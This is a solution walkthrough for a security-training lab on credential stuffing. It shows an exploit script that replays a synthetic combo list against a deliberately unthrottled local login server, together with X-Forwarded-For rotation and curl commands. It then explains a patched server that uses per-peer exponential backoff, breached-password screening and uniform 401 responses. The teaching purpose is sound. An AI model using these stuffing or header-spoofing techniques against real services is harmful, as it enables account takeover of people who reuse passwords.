# Solution — Lab 18b Credential stuffing, and the throttles that stop it

> **Spoiler warning.** This is the full answer. Try LAB.md steps 1–3 and the two hints first, especially designing the throttle yourself.
>
> **Time to follow along:** 25–40 min · **Where to run it:** `modules/18-offensive-ops-red-team/labs/credential-stuffing/`, any OS with Python 3.9+ and `curl`. The server binds to `127.0.0.1:21020` only. All credentials are synthetic (`example.com`/`example.org`, obviously fake passwords).

---

## 1. The bug in one paragraph

`vulnerable/server.py`'s `/login` handler does exactly one thing: `if stored is not None and hmac.compare_digest(_h(pw), stored)` → 200 with a session, else 401. There's no limit on how many attempts a client may make, no per-IP or per-account counter, and no check of whether a password is already public. `/register` happily stores any password, including `password`. So an attacker with a combo list from someone else's breach can replay it as fast as the network allows. `victim@example.com` reused `hunter2-breached`, which is the 20th pair in the synthetic combo list (`data/leaked_credentials.txt`, file line 27), and the attacker confirms it on the 20th request, well inside a 25-request budget. No password was "guessed"; the weakness is unlimited attempts plus a reused, already-breached password.

## 2. Background you need

* **Weak and stuffed credentials** (module README [§4.3](../../README.md#43-weak-and-stuffed-credentials)): stuffing replays real `email:password` pairs from another site's breach; spraying tries one common password across many accounts. ATT&CK T1110 (Brute Force: .004 is Credential Stuffing). The primary control is MFA; then breached-password screening (NIST SP 800-63B) and throttling.
* **Why a per-account limit barely helps against stuffing** (LAB.md Hint 1): each request uses a *different* username, so no single account accumulates failures. The source (IP, ASN, device) is what repeats.
* **Exponential backoff:** after N free failures, each further failure doubles the lockout (2 s, 4 s, 8 s, …). A user who mistypes a few times barely notices; a script making thousands of attempts is slowed to uselessness.
* **Request budget.** Real attackers have finite proxies, time and tolerance for being throttled. The exploit models that with a 25-request budget: a defense wins if it pushes the valid pair out of budget.

The two outcomes:

```
 vulnerable (no limits)                      patched (per-peer backoff + breach check)
 req  1 nobody1@... password    401          req 1-5  401                    (free attempts)
 req  2 nobody2@... 123456      401          req 5    -> lock 2 s
 ...                                         req 6+   429 Retry-After: 2     (locked; rotating a fake
 req 20 victim@...  hunter2-... 200 ✓                                         X-Forwarded-For changes nothing)
 => session obtained                         req 25   budget spent, victim's line never tested
                                             and even if tested: same 401, no session
```

The patched throttle keys on the **TCP peer address**, not on `X-Forwarded-For`. A fleet-wide
failed-login counter is the third layer, and the breach check is the fourth. A correct but
breached password returns the **same 401** as a wrong one (no oracle) and triggers an
out-of-band reset for the real owner.

## 3. Step-by-step walkthrough

All commands run from the lab directory:

```bash
cd modules/18-offensive-ops-red-team/labs/credential-stuffing
```

### Step 1. Read the data and the server (LAB.md step 1)

`data/leaked_credentials.txt` has 30 synthetic pairs after the comment header. The one that also works here is line 20 of the pairs:

```
nobody1@example.com:password
nobody2@example.com:123456
...
nobody19@example.org:shadow-synthetic
victim@example.com:hunter2-breached
nobody20@example.com:master-fake
...
```

`data/breached_passwords.txt` is a synthetic breach corpus (15 passwords) that includes `hunter2-breached`. What limits attempts in `vulnerable/server.py`? Nothing:

```python
if path == "/login":
    stored = USERS.get(user)
    if stored is not None and hmac.compare_digest(_h(pw), stored):
        # no throttle, no breach check: a correct guess always wins
        self._json(200, {"ok": True, "session": ...})
    else:
        self._json(401, {"error": "invalid credentials"})
```

One good property worth keeping: the response is the same `401 {"error": "invalid credentials"}` for an unknown user and for a wrong password, so the login doesn't tell an attacker which emails have accounts.

### Step 2. Start the vulnerable server and stuff it (LAB.md step 2)

```bash
python3 vulnerable/server.py 21020 &
```

```
[vulnerable] listening on http://127.0.0.1:21020
```

Note the PID (`echo $!`).

```bash
python3 exploit/exploit.py 21020
```

```
[20/25] VALID PAIR FOUND: victim@example.com (combo line 20) session=sess-ffbe8cff4f9f8d8b
EXPLOIT SUCCEEDED
```

Twenty requests, one session. With a smaller budget the same attack fails, which shows what the "budget" means:

```bash
python3 exploit/exploit.py 21020 --budget 10
```

```
spent 10 requests, 0 throttled (429), no session obtained within budget
EXPLOIT FAILED
```

Note `0 throttled`: the server never pushed back. A real combo list has millions of lines, so the attacker's budget is the only limit.

Enumeration check by hand (same response for a real and a non-existent account):

```bash
curl -s -w ' [%{http_code}]\n' -d 'username=victim@example.com&password=wrong' http://127.0.0.1:21020/login
curl -s -w ' [%{http_code}]\n' -d 'username=nobody@example.com&password=wrong' http://127.0.0.1:21020/login
curl -s -w ' [%{http_code}]\n' -d 'username=x@example.com&password=password' http://127.0.0.1:21020/register
```

```
{"error": "invalid credentials"} [401]
{"error": "invalid credentials"} [401]
{"ok": true} [201]
```

The last line: registration accepts `password`, the most breached password there is.

Stop the server: `kill <PID>`.

### Step 3. Start the patched server and stuff it again (LAB.md step 4)

```bash
python3 patched/server.py 21020 &
python3 exploit/exploit.py 21020
```

```
[patched] listening on http://127.0.0.1:21020; trusted proxies: none
spent 25 requests, 20 throttled (429), no session obtained within budget
EXPLOIT FAILED
```

Five real attempts (combo lines 1–5), then 20 bounces off `429`. The victim's line 20 was never even tested. The lock is 2 s after the 5th failure, doubling with each further failure (4, 8, 16 s … capped at 1 hour). Rejected `429` requests don't count as failures or extend the lock; only real failed checks do.

The backoff, step by step (all requests come from the same TCP peer, `127.0.0.1`):

```bash
for i in 1 2 3 4 5 6 7; do
  curl -s -o /dev/null -w "try $i: %{http_code}\n" \
    -d "username=nobody$i@example.com&password=x" http://127.0.0.1:21020/login
done
```

```
try 1: 401
try 2: 401
try 3: 401
try 4: 401
try 5: 401
try 6: 429
try 7: 429
```

Note: this patched server **ignores `X-Forwarded-For`** by default, so adding `-H 'X-Forwarded-For: …'` changes nothing. The key is the real peer address. To model a load balancer, start it with that LB's address trusted — then the right-most non-proxy XFF hop becomes the client:

```bash
TRUSTED_PROXIES=127.0.0.1 python3 patched/server.py 21020 &
for i in 1 2 3 4 5 6 7; do
  curl -s -o /dev/null -w "try $i: %{http_code}\n" -H 'X-Forwarded-For: 192.0.2.99' \
    -d "username=nobody$i@example.com&password=x" http://127.0.0.1:21020/login
done
```

```
try 1: 401
try 2: 401
try 3: 401
try 4: 401
try 5: 401
try 6: 429
try 7: 429
```

Now the throttle keys on the claimed `192.0.2.99`, because the peer (`127.0.0.1`) is a trusted proxy. That's the only configuration in which `X-Forwarded-For` is believed.

### Step 4. The second layer: breached-password screening (no oracle)

Now pretend the attacker beat the throttle (say, with a genuinely clean source) and reached the victim's line. To see the login logic without the throttle masking it, run a server that trusts `127.0.0.1` as a proxy and send each request a fresh claimed IP:

```bash
TRUSTED_PROXIES=127.0.0.1 python3 patched/server.py 21020 &
curl -s -w ' [%{http_code}]\n' -H 'X-Forwarded-For: 192.0.2.150' \
  -d 'username=victim@example.com&password=hunter2-breached' http://127.0.0.1:21020/login
curl -s -w ' [%{http_code}]\n' -H 'X-Forwarded-For: 192.0.2.151' \
  -d 'username=victim@example.com&password=totally-wrong'     http://127.0.0.1:21020/login
```

```
{"error": "invalid credentials"} [401]
{"error": "invalid credentials"} [401]
```

The correct-but-breached password and the wrong password return **byte-for-byte the same 401**. The attacker can't tell them apart, so the login is not an oracle that confirms a valid pair. No session is issued for the breached password, and the real owner is notified out of band. The server log shows the simulated reset flow:

```
[patched] OOB password reset required for victim@example.com: correct password is in the breach corpus; reset link sent to the address on file (simulated)
```

Registration refuses breached passwords up front (case-insensitive):

```bash
curl -s -w ' [%{http_code}]\n' -H 'X-Forwarded-For: 192.0.2.152' \
  -d 'username=bob@example.com&password=Password1' http://127.0.0.1:21020/register
```

```
{"error": "password appears in a breach corpus; choose another"} [422]
```

### Step 5. The X-Forwarded-For rotation trick fails

A classic way to beat a per-IP throttle is to send a **different** `X-Forwarded-For` on every request (what residential-proxy rotation does for real). `exploit.py --rotate-xff` does exactly that. Against the default patched server it buys nothing, because the throttle keys on the real TCP peer and ignores the untrusted header:

```bash
python3 patched/server.py 21020 &       # fresh server, no trusted proxies
python3 exploit/exploit.py 21020 --rotate-xff
```

```
spent 25 requests (rotating X-Forwarded-For), 20 throttled (429), no session obtained within budget
EXPLOIT FAILED
```

Same 5-then-throttled pattern as the plain run: the 25 rotated IPs all collapse to one peer. Against the **vulnerable** server the trick lands exactly as before (there's no throttle to beat), which is why `test.sh` runs `--rotate-xff` against both. And the fleet-wide signal fires during the run even though no single bucket is hot for long:

```
[patched] ALERT global failed-login rate 21/60s exceeds 20: possible distributed credential stuffing
```

That global counter is the layer that still reacts when an attacker really does have many source IPs (a botnet or real proxies), where the per-peer throttle alone wouldn't.

### Step 6. A real user still works

```bash
python3 exploit/exploit.py 21020 --legit
```

On a **freshly started** patched server:

```
[legit] strong-password user registered and logged in fine
EXPLOIT SUCCEEDED
```

If you run `--legit` on the same server right after the stuffing run, you get:

```
[legit] login -> 429 {'error': 'too many attempts', 'retry_after': 1.8}
EXPLOIT FAILED
```

because `--legit` comes from the same TCP peer (`127.0.0.1`) that the stuffing run just locked; the `X-Forwarded-For` the exploit sets is ignored by default, so it can't help or hurt here. Restart the server (or wait for the lock to expire) and run it again. `test.sh` starts a new server for every run, so it isn't affected.

Stop the server: `kill <PID>`.

## 4. The exploit, explained line by line

`exploit/exploit.py`:

```python
ATTACKER_IP = "203.0.113.77"  # TEST-NET-3, synthetic
...
xff = f"203.0.113.{(spent % 250) + 1}" if rotate_xff else ATTACKER_IP
status, body = _post(port, "/login", {"username": u, "password": p}, xff=xff)
```
By default every request claims one synthetic source (`203.0.113.77`), modelling a single attacking host. With `--rotate-xff` it sends a different `X-Forwarded-For` each time, the header trick a naive per-IP throttle would fall for. The patched server ignores both unless the peer is a trusted proxy.

```python
def load_combo():
    ...
        if not line or line.startswith("#") or ":" not in line: continue
        u, p = line.split(":", 1)
```
Parses `email:password` lines. `split(":", 1)` keeps any `:` inside the password.

```python
for i, (u, p) in enumerate(pairs, 1):
    if spent >= budget: break
    status, body = _post(port, "/login", {"username": u, "password": p})
    spent += 1
    if status == 200 and body.get("ok"):
        print(f"[{spent}/{budget}] VALID PAIR FOUND: ..."); print("EXPLOIT SUCCEEDED"); return 0
    if status == 429: throttled += 1
```
Every request costs budget, including ones that bounce off `429`. This exploit is deliberately "dumb": it doesn't wait for `Retry-After` (Stretch goal 1 makes it smart and measures how expensive that gets). Only a `200` with `"ok": true` counts as success — and because the patched server answers a correct-but-breached password with the same `401` as any failure, the exploit can't even recognise that it hit the right pair.

```python
def legit(port) -> int:
    user, pw = "newcomer@example.com", "9Qw!zXr2_Lm7vBpT"
    s1, _ = _post(port, "/register", ...)   # 201 or 409 accepted
    s2, body = _post(port, "/login", ...)
```
The functional check: a strong, unique password must register and log in. A fix that locks everyone out isn't a fix.

## 5. The fix, explained

Vulnerable vs patched `/login`:

```diff
 if path == "/login":
+    with _lock:
+        rem = max(_check_locked(_state_ip, ip), _check_locked(_state_acct, user))
+        if rem > 0:
+            _record_global_fail()
+            self._json(429, {"error": "too many attempts", "retry_after": round(rem, 1)},
+                       extra=[("Retry-After", str(int(rem) + 1))])
+            return
     stored = USERS.get(user)
-    if stored is not None and hmac.compare_digest(_h(pw), stored):
+    cand = _h(pw)                              # always hash: constant cost for unknown users
+    ok = hmac.compare_digest(cand, stored if stored is not None else _DUMMY) and stored is not None
+    if ok and pw.lower() in BREACHED:
+        with _lock:                            # correct, but breached: answer EXACTLY like a failure
+            _record_fail(_state_ip, ip); _record_fail(_state_acct, user); _record_global_fail()
+            if user not in RESET_REQUIRED:
+                RESET_REQUIRED.add(user); log(f"OOB password reset required for {user}: ...")
+        self._json(*INVALID)                   # == (401, {"error": "invalid credentials"})
+        return
+    if ok:
+        with _lock:
+            _record_success(_state_ip, ip); _record_success(_state_acct, user)
         self._json(200, {"ok": True, "session": ...})
     else:
+        with _lock:
+            _record_fail(_state_ip, ip); _record_fail(_state_acct, user); _record_global_fail()
         self._json(*INVALID)
```

The client IP comes from the TCP peer, not the header:

```python
def client_ip(peer, xff):
    if peer not in TRUSTED_PROXIES or not xff:   # empty TRUSTED_PROXIES in the lab -> always the peer
        return peer
    for hop in reversed([h.strip() for h in xff.split(",") if h.strip()]):
        if hop not in TRUSTED_PROXIES:           # right-most hop our own proxy appended
            return hop
    return peer
```

and in `/register`: `if pw.lower() in BREACHED: 422`.

The backoff function:

```python
THRESHOLD = 5; BASE_BACKOFF = 2.0; MAX_BACKOFF = 3600.0; WINDOW = 900.0
def _record_fail(table, key):
    st["fails"] = [t for t in st["fails"] if now - t < WINDOW] + [now]   # sliding 15-min window
    over = len(st["fails"]) - THRESHOLD
    if over >= 0:
        st["locked_until"] = now + min(MAX_BACKOFF, BASE_BACKOFF * (2 ** over))
```

Failure 5 → locked 2 s; failure 6 → 4 s; failure 7 → 8 s; … capped at 1 hour. Failures older than 15 minutes drop out.

| Defense | Hole it closes |
|---|---|
| per-peer backoff (`_state_ip`, keyed on the TCP peer) | one source spraying a combo list (the stuffing case) |
| peer taken from the socket, `X-Forwarded-For` honoured only from `TRUSTED_PROXIES` | the header-rotation trick (Step 5); spoofing the source |
| per-account backoff (`_state_acct`) | many sources hammering one account (targeted brute force) |
| global failed-login signal (`_record_global_fail` → ALERT) | distributed stuffing that spreads across many real IPs so no single bucket is hot |
| breach check at login → same 401, no session, OOB reset flag | a correct but publicly known password is not a credential any more — and the response doesn't confirm it |
| breach check at registration → 422 | users can't choose a known-breached password in the first place |
| `_record_success` clears both counters | a user who finally types it right isn't penalised later |
| always hash (`_DUMMY` for unknown users) | timing side channel that would reveal which usernames exist |
| `threading.Lock` around state | `ThreadingHTTPServer` handles requests concurrently; no race to sneak extra attempts in |
| identical `401` for unknown user, wrong password **and** correct-but-breached | no account enumeration and no "valid pair" oracle |

**What it still does NOT cover:**

* **Distributed, low-and-slow stuffing** with genuinely different IPs (residential proxies). The per-peer throttle sees one attempt per address, so it never trips. The global signal in this lab only *alerts*; in production it would also raise a challenge (CAPTCHA / proof-of-work) or step-up, backed by IP/ASN reputation, device fingerprinting and velocity across all accounts.
* **Trusting the wrong proxy list.** `TRUSTED_PROXIES` must be exactly your edge. Trust too much (e.g. a cloud CDN whose XFF a customer controls) and the header trick works again; trust too little and every user looks like one IP (your LB) and locks the whole site out. Get the hop count right for your topology.
* **Lockout as DoS.** A per-account limit lets anyone lock a victim out on purpose. This one is lenient (short, exponential, clears on success); avoid hard lockouts.
* **The corpus is tiny.** Real screening uses Pwned Passwords (k-anonymity range API, Stretch goal 3) or a large offline hash set.
* **The OOB reset is simulated.** A log line and an in-memory `RESET_REQUIRED` set stand in for emailing the owner a reset link and forcing a reset on next real login. The point is that the *client* response reveals nothing; the owner is reached through a channel the attacker doesn't control.
* **The real fix is MFA**, ideally phishing-resistant (passkeys/WebAuthn). A correct password alone stops being enough.

## 6. Verify

```bash
bash test.sh
```

```
== stuffing vs vulnerable ==
[20/25] VALID PAIR FOUND: victim@example.com (combo line 20) session=sess-ffbe8cff4f9f8d8b
EXPLOIT SUCCEEDED
== stuffing vs patched ==
spent 25 requests, 20 throttled (429), no session obtained within budget
EXPLOIT FAILED
== functional check vs patched (real user) ==
[legit] strong-password user registered and logged in fine
EXPLOIT SUCCEEDED
== XFF-rotation trick vs vulnerable ==
[20/25] VALID PAIR FOUND: victim@example.com (combo line 20) session=sess-ffbe8cff4f9f8d8b
EXPLOIT SUCCEEDED
== XFF-rotation trick vs patched ==
spent 25 requests (rotating X-Forwarded-For), 20 throttled (429), no session obtained within budget
EXPLOIT FAILED
PASS: stuffing (plain and XFF-rotating) succeeds on vulnerable, is blocked on patched, real login still works
```

`test.sh` first checks that port 21020 is free and aborts with a clear message if a stale server is holding it (override with `PORT=...`). It then starts a fresh server for each run and kills it afterwards.

## 7. If you're stuck / common mistakes

| Symptom | Cause | Fix |
|---|---|---|
| `ERROR: port 21020 is already in use` | a server you started by hand (or a previous failed run) still holds the port | `fuser -k 21020/tcp` on Linux, `lsof -ti tcp:21020 \| xargs kill` on macOS (or `pgrep -af server.py` then `kill`); or `PORT=21021 bash test.sh` |
| `--legit` prints `login -> 429` | run on the same server right after stuffing; `--legit` comes from the same peer the stuffing run locked | restart the server or wait for the lock (seconds) |
| your `--rotate-xff` run bypasses the throttle | you keyed the throttle on `X-Forwarded-For` instead of the TCP peer | key on `self.client_address[0]`; trust XFF only from `TRUSTED_PROXIES` |
| `OSError: [Errno 98] Address already in use` (macOS `Errno 48`) | port busy | stop the old server |
| your throttle never fires | you keyed it on username only | stuffing uses a new username each time; key on the client IP (and ASN/device) |
| your throttle locks the legit user | you counted `429` rejections as failures, or never cleared on success | count only real failed checks; clear counters on success |
| `--legit` gets `422` at registration | your breach list includes the legit password, or you check substrings | exact match against the corpus (case-insensitive) |
| victim gets `200` on your patched server | breach check only at registration | the victim's password predates the check; also screen at login |

## 8. Check your understanding

1. Why does a per-account lockout do almost nothing against credential stuffing?
<details><summary>Answer</summary>
Each request tries a different username from the combo list, so no account sees more than one failure. The thing that repeats is the source (IP, ASN, device, TLS fingerprint), so that's what the throttle must key on.
</details>

2. A correct-but-breached password and a wrong password both return 401 here. Why does that matter, and how is the real owner still told?
<details><summary>Answer</summary>
If the correct-but-breached case had its own status or body (the earlier version returned 403), the login would be an oracle: the attacker learns the pair is valid even without a session and can try it on other sites. Returning the identical 401 removes that signal. The owner is notified through a channel the attacker doesn't control — in the lab, a log line and the <code>RESET_REQUIRED</code> flag stand in for an email with a reset link.
</details>

3. The `--rotate-xff` trick defeats a naive per-IP throttle but fails here. Why, and when would `X-Forwarded-For` be believed?
<details><summary>Answer</summary>
The throttle keys on the TCP peer address, which the attacker can't change by setting a header, so 25 rotated XFF values all land in one bucket. <code>X-Forwarded-For</code> is believed only when the direct peer is in <code>TRUSTED_PROXIES</code> (your own load balancer); then the client is the right-most hop that isn't itself a trusted proxy. Against genuinely distributed sources the per-peer throttle wouldn't trip, which is what the global failed-login signal (and, in production, device/ASN reputation and challenges) is for.
</details>

4. Why exponential backoff instead of a fixed 15-minute lockout after 5 failures?
<details><summary>Answer</summary>
A real user who mistypes a few times waits seconds, not 15 minutes, so support tickets and DoS-by-lockout are smaller. A script that keeps going faces 2, 4, 8, 16 … seconds per attempt, which quickly makes a large list uneconomic from one source.
</details>

5. What single control makes this whole attack class mostly irrelevant?
<details><summary>Answer</summary>
MFA, ideally phishing-resistant (passkeys/WebAuthn). A stolen or reused password alone no longer logs anyone in.
</details>
